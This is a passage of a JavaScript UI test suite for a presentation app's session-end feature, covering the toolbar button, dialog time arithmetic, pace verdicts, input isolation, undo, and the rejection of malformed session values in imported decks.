      if (_$("[data-testid='present-session-bar']")) throw new Error("bar shown with the presenter view open");
      _key("s");
      await _waitFor(() => !_$("[data-testid='presenter-view']"), 1500);
      hooks.setSessionForTest(null);
      await _waitFor(() => !_$("[data-testid='present-session-bar']"), 1500).catch(() => { throw new Error("bar shown without a session"); });
      hooks.setSessionForTest({ start: Date.now() - 270 * 60000, end: Date.now() - 240 * 60000 });
      await _wait(1300);
      if (hooks.getSessionForTest() === null) throw new Error("stale session did not reach state");
      if (_$("[data-testid='present-session-bar']")) throw new Error("bar shown for an expired session");
      hooks.setSessionForTest({ start: Date.now() - 10 * 60000, end: Date.now() + 20 * 60000 });
      await _waitFor(() => _$("[data-testid='present-session-bar']"), 2000);
      await _exitFullscreen();
      await _wait(200);
      if (_$("[data-testid='present-session-bar']")) throw new Error("bar shown in the editor");
    } finally { await _sesUiLeave(); }
  }},
]);

// ── Session end: editor toolbar, dialog, live ingress, bar geometry (v13.80, P3)
const _sesTbBtn = () => _$("[data-testid='session-end-btn']");
// The icon-only button carries its state in data-live, title and aria-label.
// end = null: "Set session end"; end = a number: the live session end.
const _sesTbIs = (end) => {
  const b = _sesTbBtn();
  if (!b) return false;
  const tip = end == null ? "Set session end" : `Session ends ${fmtClock(end)} — click to change`;
  return b.dataset.live === (end == null ? "0" : "1") && b.title === tip && b.getAttribute("aria-label") === tip && b.textContent === "🕒";
};
const _sesTbDesc = () => { const b = _sesTbBtn(); return b ? `${b.dataset.live} | ${b.title} | ${b.textContent}` : "no button"; };
const _sesTbOpen = async () => {
  _click(_sesTbBtn());
  return _waitFor(() => _$("[data-testid='session-dialog']"), 1500);
};
// "M:SS" / "H:MM:SS" groups in a string -> seconds; non-numeric rest -> "#".
const _sesSecs = (t) => (String(t).match(/\d+(?::\d\d)+/g) || []).map((x) => x.split(":").reduce((a, b) => a * 60 + +b, 0));
const _sesShape = (t) => String(t).replace(/\d+(?::\d\d)+/g, "#");
const _sesRgb = (hex) => `rgb(${parseInt(hex.slice(1, 3), 16)}, ${parseInt(hex.slice(3, 5), 16)}, ${parseInt(hex.slice(5, 7), 16)})`;
// Import a deck through the real Import button path (hidden file input -> loadDeckFile).
const _sesImport = async (deck) => {
  const input = _$("input[type='file'][accept='.json,.vela']");
  if (!input) throw new Error("import file input missing");
  const dt = new DataTransfer();
  dt.items.add(new File([JSON.stringify(deck)], "session-test.vela", { type: "application/json" }));
  input.files = dt.files;
  input.dispatchEvent(new Event("change", { bubbles: true }));
};

uiSuite("session-editor-dialog", [
  { name: "SD1: End typed directly updates Minutes and the summary; Set stores { start, end }", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _editorSetup();
      const t0 = Date.now();
      await _sesTbOpen();
      _sesUiSet(_$("[data-testid='session-start-input']"), "09:00");
      _sesUiSet(_$("[data-testid='session-end-input']"), "10:15");
      await _wait(80);
      if (_$("[data-testid='session-minutes-input']").value !== "75") throw new Error("minutes not 75: " + _$("[data-testid='session-minutes-input']").value);
      if (!/^09:00 → 10:15 \(75 min\) · /.test(_$("[data-testid='session-summary']").textContent)) throw new Error("summary: " + _$("[data-testid='session-summary']").textContent);
      if (_$("[data-testid='session-set']").disabled) throw new Error("Set disabled for a valid End");
      _click("[data-testid='session-set']");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      const t1 = Date.now(); // the dialog's `now` is in [t0, t1]: accept either side of a day roll
      const wants = [t0, t1].map((t) => JSON.stringify(resolveSessionTimes("09:00", "10:15", sessionDialogBase(null, t), t)));
      if (!wants.includes(JSON.stringify(hooks.getSessionForTest()))) throw new Error(`stored session ${JSON.stringify(hooks.getSessionForTest())}, want one of ${wants.join(" / ")}`);
    } finally { await _sesUiLeave(); }
  }},
  { name: "SD2: End equal to Start is the next day (24 h) and is accepted", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _editorSetup();
      const d0 = new Date(Date.now());
      await _sesTbOpen();
      _sesUiSet(_$("[data-testid='session-start-input']"), "14:20");
      _sesUiSet(_$("[data-testid='session-end-input']"), "14:20");
      await _wait(80);
      // Same local-date arithmetic as the app: on a DST change day the wall-clock
      // 24 h is 23 h or 25 h; 25 h is over the 24 h cap, so Set stays disabled.
      const wallLen = new Date(d0.getFullYear(), d0.getMonth(), d0.getDate() + 1, 14, 20) - new Date(d0.getFullYear(), d0.getMonth(), d0.getDate(), 14, 20);
      if (wallLen > 86400000) {
        if (!_$("[data-testid='session-set']").disabled) throw new Error("Set enabled for a 25 h session (DST day)");
        return;
      }
      if (wallLen < 86400000) {
        if (_$("[data-testid='session-minutes-input']").value !== String(Math.round(wallLen / 60000))) throw new Error("minutes not 1380 on a DST day");
        return;
      }
      if (_$("[data-testid='session-minutes-input']").value !== "1440") throw new Error("minutes not 1440");
      if (_$("[data-testid='session-set']").disabled) throw new Error("Set disabled for a 24 h session");
      _click("[data-testid='session-set']");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      const s = hooks.getSessionForTest();
      if (!s || s.end - s.start !== 86400000) throw new Error("stored session is not 24 h: " + JSON.stringify(s));
    } finally { await _sesUiLeave(); }
  }},
  { name: "SD3: Minutes 0 and 1441 disable Set; a valid value enables it again", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _editorSetup();
      await _sesTbOpen();
      _click("[data-testid='session-chip-30']"); await _wait(60);
      if (_$("[data-testid='session-set']").disabled) throw new Error("Set disabled after chip 30");
      const mi = _$("[data-testid='session-minutes-input']");
      for (const v of ["0", "1441"]) {
        _sesUiSet(mi, v); await _wait(60);
        if (!_$("[data-testid='session-set']").disabled) throw new Error(`Set enabled with Minutes ${v}`);
        mi.focus(); _key("Enter"); await _wait(80);
        if (hooks.getSessionForTest() !== null) throw new Error(`Enter stored a session with Minutes ${v}`);
      }
      _sesUiSet(mi, "45"); await _wait(60);
      if (_$("[data-testid='session-set']").disabled) throw new Error("Set disabled with Minutes 45");
      _click("[data-testid='session-cancel']");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      if (hooks.getSessionForTest() !== null) throw new Error("Cancel stored a session");
    } finally { await _sesUiLeave(); }
  }},
  // Summary wording: "<start> → <end> (<N> min) · <state>". The state comes
  // from the resolved times against now (the same rule the dialog uses), so a
  // run near midnight (day roll) checks the state the dialog really has.
  { name: "SD-W1: summary before the start says 'starts in'", fn: async () => {
    try {
      _sesUiNeedHooks().setSessionForTest(null);
      await _editorSetup();
      await _sesTbOpen();
      const t = Date.now(), st = fmtClock(t + 3600000), en = fmtClock(t + 7200000);
      _sesUiSet(_$("[data-testid='session-start-input']"), st);
      _sesUiSet(_$("[data-testid='session-end-input']"), en);
      await _wait(80);
      const txt = _$("[data-testid='session-summary']").textContent;
      if (!new RegExp(`^${st} → ${en} \\(60 min\\) · starts in \\d+:\\d\\d(:\\d\\d)?$`).test(txt)) throw new Error("summary: " + txt);
      if (!/^Deck needs ~\d+ min · session is 60 min$/.test(_$("[data-testid='session-precheck']").textContent)) throw new Error("precheck: " + _$("[data-testid='session-precheck']").textContent);
    } finally { await _sesUiLeave(); }
  }},
  { name: "SD-W2: summary of a running session says '<countdown> left'; after the end it says 'ended … ago'", fn: async () => {
    const realNow = Date.now;
    try {
      _sesUiNeedHooks().setSessionForTest(null);
      await _editorSetup();
      await _sesTbOpen();
      const t = Date.now(), st = fmtClock(t - 3600000), en = fmtClock(t + 3600000);
      _sesUiSet(_$("[data-testid='session-start-input']"), st);
      _sesUiSet(_$("[data-testid='session-end-input']"), en);
      await _wait(80);
      const r = resolveSessionTimes(st, en, sessionDialogBase(null, t), t);
      const now = Date.now();
      const want = now < r.start ? "starts in \\d+:\\d\\d(:\\d\\d)?" : now < r.end ? "\\d+:\\d\\d(:\\d\\d)? left" : "ended \\d+:\\d\\d(:\\d\\d)? ago";
      let txt = _$("[data-testid='session-summary']").textContent;
      if (!new RegExp(`^${st} → ${en} \\(120 min\\) · ${want}$`).test(txt)) throw new Error("running summary: " + txt);
      if (now >= r.start && now < r.end && !/ left$/.test(txt)) throw new Error("running session does not say left: " + txt);
      // After the end: move the clock past it for one render (restored in finally).
      const late = r.end + 125000;
      Date.now = () => late;
      _sesUiSet(_$("[data-testid='session-minutes-input']"), "119");
      await _wait(80);
      txt = _$("[data-testid='session-summary']").textContent;
      Date.now = realNow;
      const r2 = resolveSessionTimes(st, fmtClock(r.start + 119 * 60000), sessionDialogBase(null, t), t);
      const ago = fmtCountdown((late - r2.end) / 1000);
      if (txt !== `${st} → ${fmtClock(r2.end)} (119 min) · ended ${ago} ago`) throw new Error("ended summary: " + txt);
    } finally { Date.now = realNow; await _sesUiLeave(); }
  }},
  { name: "SD-W3: Minutes 0 gives no valid session: no summary times and no stale 'session is N min'", fn: async () => {
    try {
      _sesUiNeedHooks().setSessionForTest(null);
      await _editorSetup();
      await _sesTbOpen();
      _sesUiSet(_$("[data-testid='session-start-input']"), "09:00");
      _sesUiSet(_$("[data-testid='session-end-input']"), "10:00");
      await _wait(80);
      if (!/ · session is 60 min$/.test(_$("[data-testid='session-precheck']").textContent)) throw new Error("valid precheck: " + _$("[data-testid='session-precheck']").textContent);
      _sesUiSet(_$("[data-testid='session-minutes-input']"), "0");
      await _wait(80);
      const pre = _$("[data-testid='session-precheck']").textContent;
      if (!/^Deck needs ~\d+ min$/.test(pre)) throw new Error("invalid precheck: " + pre);
      if (_$("[data-testid='session-summary']").textContent !== "Enter a start and an end (1 min to 24 h)") throw new Error("invalid summary: " + _$("[data-testid='session-summary']").textContent);
      if (!_$("[data-testid='session-set']").disabled) throw new Error("Set enabled for Minutes 0");
    } finally { await _sesUiLeave(); }
  }},
  // Review fix F3: the summary describes the session that Set would store
  // (resolveSessionDialogSet): unchanged fields keep the ended session.
  { name: "SD-W4: an unchanged ended session says 'ended … ago'; a changed one shows the day-shifted session", fn: async () => {
    try {
      const t = Date.now(), live = { start: t - 3600000, end: t - 1200000 };
      _sesUiNeedHooks().setSessionForTest(live);
      await _editorSetup();
      await _sesTbOpen();
      await _wait(80);
      let txt = _$("[data-testid='session-summary']").textContent;
      const m = new RegExp(`^${fmtClock(live.start)} → ${fmtClock(live.end)} \\(40 min\\) · ended (\\d+:\\d\\d(?::\\d\\d)?) ago$`).exec(txt);
      if (!m) throw new Error("unchanged ended summary: " + txt);
      const ago = _sesSecs(m[1])[0];
      if (ago < 1195 || ago > 1270) throw new Error(`ended ${ago} s ago, want about 1200`);
      _sesUiSet(_$("[data-testid='session-minutes-input']"), "39");
      await _wait(80);
      txt = _$("[data-testid='session-summary']").textContent;
      const st = _$("[data-testid='session-start-input']").value, en = _$("[data-testid='session-end-input']").value;
      const m2 = new RegExp(`^${st} → ${en} \\(39 min\\) · starts in (\\d+:\\d\\d:\\d\\d)$`).exec(txt);
      if (!m2) throw new Error("changed summary: " + txt);
      const r = resolveSessionDialogSet(st, en, sessionDialogBase(live, t), Date.now(), live);
      if (!r || r.keep || r.session.start <= Date.now()) throw new Error("Set would not store a day-shifted session");
      const secs = _sesSecs(m2[1])[0], want = (r.session.start - Date.now()) / 1000;
      if (Math.abs(secs - want) > 5) throw new Error(`starts in ${secs} s, Set stores a start in ${Math.round(want)} s`);
    } finally { await _sesUiLeave(); }
  }},
  // Review fix F4: a 1 s tick re-renders the summary; it must not reset the
  // fields or move focus.
  { name: "SD-W5: the countdown updates while the dialog is open; typed values and focus stay", fn: async () => {
    try {
      const t = Date.now();
      _sesUiNeedHooks().setSessionForTest({ start: t - 600000, end: t + 1200000 });
      await _editorSetup();
      await _sesTbOpen();
      await _wait(80);
      const endIn = _$("[data-testid='session-end-input']"), minIn = _$("[data-testid='session-minutes-input']");
      const en = fmtClock(t + 25 * 60000);
      _sesUiSet(endIn, en);
      await _wait(80);
      const min0 = minIn.value, focus0 = document.activeElement;
      const s1 = _$("[data-testid='session-summary']").textContent;
      if (!/ left$/.test(s1)) throw new Error("running summary: " + s1);
      await _waitFor(() => _$("[data-testid='session-summary']")?.textContent !== s1, 2500).catch(() => { throw new Error("summary did not change in 2.5 s: " + s1); });
      if (endIn.value !== en || minIn.value !== min0) throw new Error(`fields reset: end ${endIn.value} (want ${en}), minutes ${minIn.value} (want ${min0})`);
      if (document.activeElement !== focus0) throw new Error("the tick moved focus");
      if (!/ left$/.test(_$("[data-testid='session-summary']").textContent)) throw new Error("summary after tick: " + _$("[data-testid='session-summary']").textContent);
    } finally { await _sesUiLeave(); }
  }},
]);

// ── Session end: review fixes (v13.80) ────────────────────────────
const _sesSig = (hooks) => { const s = hooks.getDeckStateForTest(); return `${s.selectedId}#${s.slideIndex}`; };
const _sesWheel = (el, n = 3) => { for (let i = 0; i < n; i++) el.dispatchEvent(new WheelEvent("wheel", { deltaY: 300, bubbles: true, cancelable: true })); };
const _sesSwipe = (el) => {
  const a = new Touch({ identifier: 7, target: el, clientX: 400, clientY: 300 }), b = new Touch({ identifier: 7, target: el, clientX: 100, clientY: 300 });
  el.dispatchEvent(new TouchEvent("touchstart", { touches: [a], targetTouches: [a], changedTouches: [a], bubbles: true, cancelable: true }));
  el.dispatchEvent(new TouchEvent("touchend", { touches: [], targetTouches: [], changedTouches: [b], bubbles: true, cancelable: true }));
};

uiSuite("session-review-fixes", [
  { name: "SR1: wheel and swipe over the Present session dialog (chip and backdrop) do not change the slide or module", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      await _sesUiOpenPresenter();
      _click("[data-testid='presenter-session-set']");
      await _waitFor(() => _$("[data-testid='session-dialog']"), 1500);
      const chip = _click("[data-testid='session-chip-30']");
      chip.focus(); await _wait(80);
      const back = chip.closest("[data-vela-modal]");
      if (!back) throw new Error("dialog backdrop has no data-vela-modal mark");
      const before = _sesSig(hooks);
      for (const [el, what] of [[chip, "chip"], [back, "backdrop"]]) {
        _sesWheel(el); await _wait(150);
        if (_sesSig(hooks) !== before) throw new Error(`wheel on the ${what} changed the slide: ${before} -> ${_sesSig(hooks)}`);
        _sesSwipe(el); await _wait(150);
        if (_sesSig(hooks) !== before) throw new Error(`swipe on the ${what} changed the slide: ${before} -> ${_sesSig(hooks)}`);
      }
      if (!_$("[data-testid='session-dialog']")) throw new Error("dialog closed");
    } finally { await _sesUiLeave(); }
  }},
  { name: "SR2: on-slide time counts only from the session start", fn: async () => {
    const S0 = _SS_T0, ses = { start: S0, end: S0 + 1800000 }, est = { est: [600, 600, 600] };
    const on = sessionOnSlideSec(S0, S0 - 600000, ses); // entered 10 min before the start
    _ssEq(on, 0, "on-slide sec at the start");
    _ssEq(computeSessionPace(est, 0, on, ses, S0).verdict, "on pace", "verdict at the start (deck fits exactly)");
    _ssEq(sessionOnSlideSec(S0 + 120000, S0 - 600000, ses), 120, "2 min after the start");
    _ssEq(sessionOnSlideSec(S0 + 120000, S0 + 60000, ses), 60, "entered after the start");
    _ssEq(sessionOnSlideSec(S0 - 60000, S0 - 600000, ses), 0, "before the start");
    _ssEq(sessionOnSlideSec(S0 + 1000, S0, null), 1, "no session: from entry");
    for (const bad of [NaN, Infinity, "x", undefined]) if (sessionOnSlideSec(bad, S0, ses) !== 0) throw new Error(`now ${String(bad)} not 0`);
    if (sessionOnSlideSec(S0 + 1000, NaN, ses) !== 1) throw new Error("NaN entry did not fall back to the start");
  }},
  { name: "SR3: dialog dates: a past session moves to the next day; a live session keeps its start date", fn: async () => {
    const at = (d, h, m) => new Date(2026, 5, d, h, m).getTime();
    let now = at(10, 23, 55);
    let r = resolveSessionTimes("00:05", "01:00", sessionDialogBase(null, now), now);
    _ssEq(r && [r.start - now, r.end], [600000, at(11, 1, 0)], "23:55: 00:05-01:00 starts in 10 min");
    now = at(10, 10, 30);
    r = resolveSessionTimes("09:00", "10:00", sessionDialogBase(null, now), now);
    _ssEq(r && [r.start, r.end], [at(11, 9, 0), at(11, 10, 0)], "10:30: 09:00-10:00 is tomorrow");
    now = at(10, 8, 0);
    r = resolveSessionTimes("09:00", "10:00", sessionDialogBase(null, now), now);
    _ssEq(r && [r.start, r.end], [at(10, 9, 0), at(10, 10, 0)], "08:00: normal case");
    let live = { start: at(9, 23, 30), end: at(10, 0, 30) };
    now = at(10, 0, 10);
    r = resolveSessionTimes("23:30", "00:45", sessionDialogBase(live, now), now);
    _ssEq(r && [r.start, r.end], [live.start, at(10, 0, 45)], "live 23:30-00:30, End 00:45 at 00:10");
    live = { start: at(9, 23, 0), end: at(10, 1, 0) };
    now = at(10, 0, 20);
    r = resolveSessionTimes("23:10", "01:00", sessionDialogBase(live, now), now);
    _ssEq(r && [r.start, r.end], [at(9, 23, 10), at(10, 1, 0)], "live 23:00-01:00, Start 23:10 at 00:20");
    // Over a DST change the next-day roll uses the local date (wall time kept).
    const d1 = new Date(at(10, 9, 0) + 86400000 * 3);
    _ssEq(new Date(resolveSessionTimes("09:00", "10:00", d1.getTime() + 7200000, d1.getTime() + 7200000).start).getHours(), 9, "rolled start keeps 09:00");
  }},
  { name: "SR4: a session in the past is set for tomorrow; the summary says starts in; the file note shows", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _editorSetup();
      await _sesTbOpen();
      const note = _$("[data-testid='session-file-note']");
      if (!note || note.textContent !== "Saved in the deck file (also in exports of the deck).") throw new Error("file note missing: " + note?.textContent);
      if (parseFloat(getComputedStyle(note).fontSize) < 13) throw new Error("file note below 13 px");
      const t = Date.now();
      _sesUiSet(_$("[data-testid='session-start-input']"), fmtClock(t - 7200000));
      _sesUiSet(_$("[data-testid='session-end-input']"), fmtClock(t - 3600000));
      await _wait(80);
      const txt = _$("[data-testid='session-summary']").textContent;
      if (!/starts in \d/.test(txt)) throw new Error("summary does not say starts in: " + txt);
      _click("[data-testid='session-set']");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      const s = hooks.getSessionForTest();
      if (!s || !(s.start > Date.now()) || !liveSession(s, Date.now())) throw new Error("stored session is not a future live session: " + JSON.stringify(s));
    } finally { await _sesUiLeave(); }
  }},
  { name: "SR5: wheel inside the Presenter View right column scrolls it and does not change the slide", fn: async () => {
    const hooks = _sesUiNeedHooks();
    let col = null;
    try {
      hooks.setSessionForTest({ start: Date.now() - 600000, end: Date.now() + 1200000 });
      await _sesUiPresent();
      await _sesUiOpenPresenter();
      const panel = _$("[data-testid='presenter-session-panel']");
      col = panel.parentElement;
      while (col && getComputedStyle(col).overflowY !== "auto") col = col.parentElement;
      if (!col) throw new Error("right column not found");
      col.style.maxHeight = "120px"; await _wait(80); // a short viewport: the column overflows
      if (!(col.scrollHeight > col.clientHeight + 1)) throw new Error("right column does not overflow");
      const before = _sesSig(hooks);
      _sesWheel(panel); await _wait(200);
      if (_sesSig(hooks) !== before) throw new Error(`wheel in the right column changed the slide: ${before} -> ${_sesSig(hooks)}`);
    } finally { if (col) col.style.maxHeight = ""; await _sesUiLeave(); }
  }},
  { name: "SR6: dialog Set with no change keeps a live session in overtime; a changed time keeps the day-shift rule", fn: async () => {
    const at = (d, h, m) => new Date(2026, 5, d, h, m).getTime();
    const live = { start: at(10, 9, 0), end: at(10, 10, 0) };
    const now = at(10, 10, 2); // 2 min over
    const base = sessionDialogBase(live, now);
    _ssEq(resolveSessionDialogSet("09:00", "10:00", base, now, live), { keep: true, session: live }, "no change");
    _ssEq(resolveSessionDialogSet("09:00", "10:12", base, now, live), { keep: false, session: { start: live.start, end: at(10, 10, 12) } }, "End = now + 10 min is today");
    _ssEq(resolveSessionDialogSet("09:00", "09:30", base, now, live), { keep: false, session: { start: at(11, 9, 0), end: at(11, 9, 30) } }, "changed to a past End moves to tomorrow");
    _ssEq(resolveSessionDialogSet("09:00", "10:00", sessionDialogBase(null, now), now, null), { keep: false, session: { start: at(11, 9, 0), end: at(11, 10, 0) } }, "no live session: a past session moves to tomorrow");
    const sec = { start: live.start + 15000, end: live.end + 42000 }; // compared to the minute; kept with its seconds
    _ssEq(resolveSessionDialogSet("09:00", "10:00", sessionDialogBase(sec, now), now, sec), { keep: true, session: sec }, "live session with seconds");
    _ssEq(resolveSessionDialogSet("9:00", "10:00", base, now, live), null, "invalid field");
    _ssEq(resolveSessionDialogSet("09:00", "10:00", base, now, { start: "x", end: 1 }), { keep: false, session: { start: at(11, 9, 0), end: at(11, 10, 0) } }, "invalid live session is ignored");
  }},
  { name: "SR7: session over by 2 min: Set with no change keeps it; End = now + 10 min is today", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      const t = Date.now();
      const ses = { start: t - 32 * 60000, end: t - 2 * 60000 };
      hooks.setSessionForTest(ses);
      await _editorSetup();
      await _sesTbOpen();
      _click("[data-testid='session-set']");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      _ssEq(hooks.getSessionForTest(), ses, "stored session after Set with no change");
      await _sesTbOpen();
      _sesUiSet(_$("[data-testid='session-end-input']"), fmtClock(Date.now() + 10 * 60000));
      await _wait(80);
      _click("[data-testid='session-set']");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      const s = hooks.getSessionForTest();
      const left = s ? s.end - Date.now() : NaN;
      if (!(left > 8 * 60000 && left < 11 * 60000)) throw new Error("End is not today at now + 10 min: " + JSON.stringify(s));
      if (s.start !== Math.floor(ses.start / 60000) * 60000) throw new Error("Start changed: " + JSON.stringify(s));
    } finally { await _sesUiLeave(); }
  }},
]);

uiSuite("session-panel-verdict", [
  { name: "SV1: in-progress verdict (ahead, on pace, behind) equals computeSessionPace for the same deck and slide", fn: async () => {
    const hooks = _sesUiNeedHooks();
    if (!VELA_TEST_STARTUP_PATCH) throw new Error("startup deck fixture missing");
    const lanes = validateAndSanitizeDeck(JSON.parse(JSON.stringify(VELA_TEST_STARTUP_PATCH)), { keepIds: true }).lanes;
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      await _sesUiOpenPresenter();
      const seq = presentSequence(lanes, hooks.getDeckStateForTest().selectedId);
      const est = sessionEstimates(seq);
      const youNum = () => { const m = /YOU · slide (\d+)/.exec(_$("[data-testid='presenter-session-panel']")?.textContent || ""); return m ? +m[1] : null; };
      const check = async (label, endInSec, want) => {
        const ses = { start: Date.now() - 60000, end: Date.now() + endInSec * 1000 };
        hooks.setSessionForTest(ses);
        const pv = await _waitFor(() => _$("[data-testid='presenter-pace']"), 2000);
        await _wait(80);
        const n = youNum();
        const idx = seq.findIndex((e) => e.num === n);
        if (idx < 0) throw new Error(`${label}: YOU slide ${n} not in the sequence`);
        const exp = computeSessionPace(est, idx, 0, ses, Date.now());
        const got = pv.textContent;
        if (_sesShape(got) !== _sesShape(exp.verdict)) throw new Error(`${label}: verdict "${got}" vs "${exp.verdict}"`);
        const a = _sesSecs(got), b = _sesSecs(exp.verdict);
        if (a.length !== b.length || a.some((x, k) => Math.abs(x - b[k]) > 10)) throw new Error(`${label}: numbers "${got}" vs "${exp.verdict}"`);
        if (getComputedStyle(pv).color !== _sesRgb(SESSION_PACE_COLORS[exp.paceKey])) throw new Error(`${label}: colour ${getComputedStyle(pv).color} vs ${exp.paceKey}`);
        if (want && !want.test(got)) throw new Error(`${label}: unexpected verdict "${got}"`);
        const gap = _$("[data-testid='presenter-pace-gap']");
        if (!gap || getComputedStyle(gap).backgroundColor !== _sesRgb(SESSION_PACE_COLORS[exp.paceKey])) throw new Error(`${label}: pace gap colour`);
        if (gap.getBoundingClientRect().width < 5.5) throw new Error(`${label}: pace gap narrower than 6 px`);
        return exp;
      };
      const n0 = await (async () => { hooks.setSessionForTest({ start: Date.now() - 60000, end: Date.now() + 3600000 }); await _waitFor(() => youNum() !== null, 2000); return youNum(); })();
      const i0 = seq.findIndex((e) => e.num === n0);
      const need0 = computeSessionPace(est, i0, 0, { start: Date.now() - 60000, end: Date.now() + 3600000 }, Date.now()).need;
      await check("ahead", Math.round(need0) + 900, /ahead · you can slow down$/);
      await check("on pace", Math.round(need0), /^on pace$/);
      await check("behind", Math.max(61, Math.round(need0) - 600), /behind · speed up$/);
    } finally { await _sesUiLeave(); }
  }},
]);

uiSuite("session-ingress-live", [
  { name: "SL1: Import of a deck with a valid session sets it; hostile sessions load as null; a deck without one clears it", fn: async () => {
    const hooks = _sesUiNeedHooks();
    if (!VELA_TEST_STARTUP_PATCH || !hooks.restoreStartupDeck) throw new Error("startup deck fixture missing");
    const deck = (session) => { const d = JSON.parse(JSON.stringify(VELA_TEST_STARTUP_PATCH)); delete d.session; if (session !== undefined) d.session = session; return d; };
    const t0 = Date.now() - 60000;
    const valid = { start: t0, end: t0 + 1800000 };
    const hostile = [
      { start: String(t0), end: t0 + 1800000 },
      { start: t0, end: String(t0 + 1800000) },
      { start: t0 + 0.5, end: t0 + 1800000 },
      { start: t0 + 1800000, end: t0 },
      { start: t0, end: t0 + 30 * 86400000 },
      [t0, t0 + 1800000],
      "x",
    ];
    try {
      await _editorSetup();
      for (const h of hostile) {
        await _sesImport(deck(valid));
        await _waitFor(() => JSON.stringify(hooks.getSessionForTest()) === JSON.stringify(valid), 2000).catch(() => { throw new Error("valid session not loaded by Import"); });
        await _sesImport(deck(h));
        await _waitFor(() => hooks.getSessionForTest() === null, 2000).catch(() => { throw new Error("hostile session kept by Import: " + JSON.stringify(h)); });
      }
      await _sesImport(deck(valid));
      await _waitFor(() => hooks.getSessionForTest() !== null, 2000);
      await _sesImport(deck(undefined));
      await _waitFor(() => hooks.getSessionForTest() === null, 2000).catch(() => { throw new Error("deck without session kept the previous session"); });
    } finally { hooks.restoreStartupDeck(); hooks.setSessionForTest?.(null); await _wait(150); }
  }},
]);

uiSuite("session-toolbar", [
  { name: "ST1: icon only; state in title/aria-label: not set without a session, ends HH:MM when live, not set when stale; timer flips it at end + 3 h", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _editorSetup();
      const btn = await _waitFor(() => _sesTbBtn(), 1500);
      if (btn.tagName !== "BUTTON" || !btn.getAttribute("aria-label") || !btn.title) throw new Error("session-end-btn is not a labelled button");
      const present = _$("[data-testid='present-btn']");
      if (btn.nextElementSibling !== present) throw new Error("session-end-btn is not immediately before present-btn");
      if (!_sesTbIs(null)) throw new Error("no-session state: " + _sesTbDesc());
      const live = { start: Date.now() - 60000, end: Date.now() + 1800000 };
      hooks.setSessionForTest(live);
      await _waitFor(() => _sesTbIs(live.end), 1500).catch(() => { throw new Error("live state: " + _sesTbDesc()); });
      const stale = { start: Date.now() - SESSION_STALE_MS - 1000 - 1800000, end: Date.now() - SESSION_STALE_MS - 1000 };
      hooks.setSessionForTest(stale);
      await _waitFor(() => _sesTbIs(null), 1500).catch(() => { throw new Error("stale state: " + _sesTbDesc()); });
      if (hooks.getSessionForTest() === null) throw new Error("stale session not kept in state");
      const soon = { start: Date.now() - SESSION_STALE_MS - 1800000 + 1500, end: Date.now() - SESSION_STALE_MS + 1500 };
      hooks.setSessionForTest(soon);
      await _waitFor(() => _sesTbIs(soon.end), 1500).catch(() => { throw new Error("nearly stale state: " + _sesTbDesc()); });
      await _waitFor(() => _sesTbIs(null), 5000).catch(() => { throw new Error("state did not go back to not set at end + 3 h: " + _sesTbDesc()); });
    } finally { await _sesUiLeave(); }
  }},
  { name: "ST2: click opens one dialog; ArrowRight / Delete / f do nothing while it is open", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _editorSetup();
      const before = JSON.stringify([hooks.getDeckStateForTest().selectedId, hooks.getDeckStateForTest().slideIndex, hooks.getHistoryCounts().past]);
      await _sesTbOpen();
      if (_$$("[data-testid='session-dialog']").length !== 1) throw new Error("more than one session dialog");
      _$("[data-testid='session-chip-15']").focus();
      for (const k of ["ArrowRight", "Delete", "f"]) { _key(k); await _wait(80); }
      document.activeElement?.blur();
      for (const k of ["ArrowRight", "Delete", "f"]) { _key(k); await _wait(80); }
      await _wait(150);
      if (!_$("[data-testid='session-dialog']")) throw new Error("a key closed the dialog");
      if (!_$("header") || hooks.getDeckStateForTest().fullscreen) throw new Error("f entered Present");
      const after = JSON.stringify([hooks.getDeckStateForTest().selectedId, hooks.getDeckStateForTest().slideIndex, hooks.getHistoryCounts().past]);
      if (after !== before) throw new Error(`editor state changed: ${before} -> ${after}`);
      _click("[data-testid='session-cancel']");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
    } finally { await _sesUiLeave(); }
  }},
  { name: "ST3: Set and Clear from the editor dialog; Ctrl+Z restores the previous session value", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _editorSetup();
      await _wait(100);
      await _sesTbOpen();
      _click("[data-testid='session-chip-30']"); await _wait(60);
      _click("[data-testid='session-set']");
      await _waitFor(() => !_$("[data-testid='session-dialog']"), 1500);
      const s1 = hooks.getSessionForTest();
      if (!s1 || s1.end - s1.start !== 1800000) throw new Error("Set did not store 30 min: " + JSON.stringify(s1));
      await _waitFor(() => _sesTbIs(s1.end), 1500);
      document.activeElement?.blur(); await _wait(80);
      _key("z", { ctrlKey: true });
      await _waitFor(() => hooks.getSessionForTest() === null, 1500).catch(() => { throw new Error("undo did not restore the empty session"); });
      await _waitFor(() => _sesTbIs(null), 1500);
      hooks.setSessionForTest(s1);
      await _waitFor(() => hooks.getSessionForTest() !== null, 1500);
      await _sesTbOpen();
      _click("[data-testid='session-clear']");
      await _waitFor(() => hooks.getSessionForTest() === null && !_$("[data-testid='session-dialog']"), 1500).catch(() => { throw new Error("Clear did not remove the session"); });
      document.activeElement?.blur(); await _wait(80);
      _key("z", { ctrlKey: true });
      await _waitFor(() => JSON.stringify(hooks.getSessionForTest()) === JSON.stringify(s1), 1500).catch(() => { throw new Error("undo did not restore the cleared session"); });
